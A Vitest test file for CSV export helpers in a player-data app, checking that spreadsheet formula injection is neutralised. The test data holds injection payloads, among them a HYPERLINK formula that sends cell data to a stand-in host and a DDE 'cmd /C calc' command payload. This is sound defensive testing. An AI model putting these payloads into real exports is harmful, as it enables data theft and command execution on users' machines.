import { describe, expect, it } from 'vitest';
import { buildCsv, csvCell } from './exportUtils';
import { PlayerData } from '../types';

describe('csvCell : valeurs ordinaires inchangées', () => {
  it('texte entre guillemets, guillemets doublés, nombres et valeurs absentes tels quels', () => {
    expect(csvCell('Joueur Fictif')).toBe('"Joueur Fictif"');
    expect(csvCell('Le "Renard"')).toBe('"Le ""Renard"""');
    expect(csvCell('Ligue, Nord')).toBe('"Ligue, Nord"');
    expect(csvCell(12)).toBe('12');
    expect(csvCell(-0.35)).toBe('-0.35');
    expect(csvCell(0)).toBe('0');
    expect(csvCell(true)).toBe('true');
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
    expect(csvCell('')).toBe('""');
  });

  it('nombre écrit en texte : jamais neutralisé', () => {
    expect(csvCell('-3.5')).toBe('"-3.5"');
    expect(csvCell('+2')).toBe('"+2"');
    expect(csvCell('-1,25')).toBe('"-1,25"');
    expect(csvCell('-.5')).toBe('"-.5"');
    expect(csvCell('-1e3')).toBe('"-1e3"');
  });

  it('caractères spéciaux hors début de cellule : inchangés', () => {
    expect(csvCell('A-B')).toBe('"A-B"');
    expect(csvCell('note = à revoir')).toBe('"note = à revoir"');
    expect(csvCell('contact@club-fictif.test')).toBe('"contact@club-fictif.test"');
  });
});

describe('csvCell : injection de formules neutralisée', () => {
  it.each([
    ['=1+1', `"'=1+1"`],
    ['=HYPERLINK("https://exemple.invalid/?x="&A1,"Voir")', `"'=HYPERLINK(""https://exemple.invalid/?x=""&A1,""Voir"")"`],
    ['+SUM(A1:A9)', `"'+SUM(A1:A9)"`],
    ['-2+3+cmd|\' /C calc\'!A0', `"'-2+3+cmd|' /C calc'!A0"`],
    ['@SUM(A1)', `"'@SUM(A1)"`],
    ['\t=1+1', `"'\t=1+1"`],
    ['\r=1+1', `"'\r=1+1"`],
    ['-', `"'-"`],
  ])('%j', (value, expected) => {
    expect(csvCell(value)).toBe(expected);
  });
});

describe('buildCsv', () => {
  it('en-têtes puis une ligne par joueur, cellule vide pour une valeur absente, notes piégées neutralisées', () => {
    const players = [
      { Player: 'Joueur Fictif', Team: 'Club Fictif', Age: 21, 'Market value': undefined, notes: '=1+1' },
      { Player: '@Joueur', Team: 'Club "B"', Age: 30, 'Market value': 1500000, notes: 'RAS' },
    ] as unknown as PlayerData[];
    expect(buildCsv(players, ['Player', 'Team', 'Age', 'Market value', 'notes'])).toBe([
      '"Player","Team","Age","Market value","notes"',
      `"Joueur Fictif","Club Fictif",21,,"'=1+1"`,
      `"'@Joueur","Club ""B""",30,1500000,"RAS"`,
    ].join('\n'));
  });
});
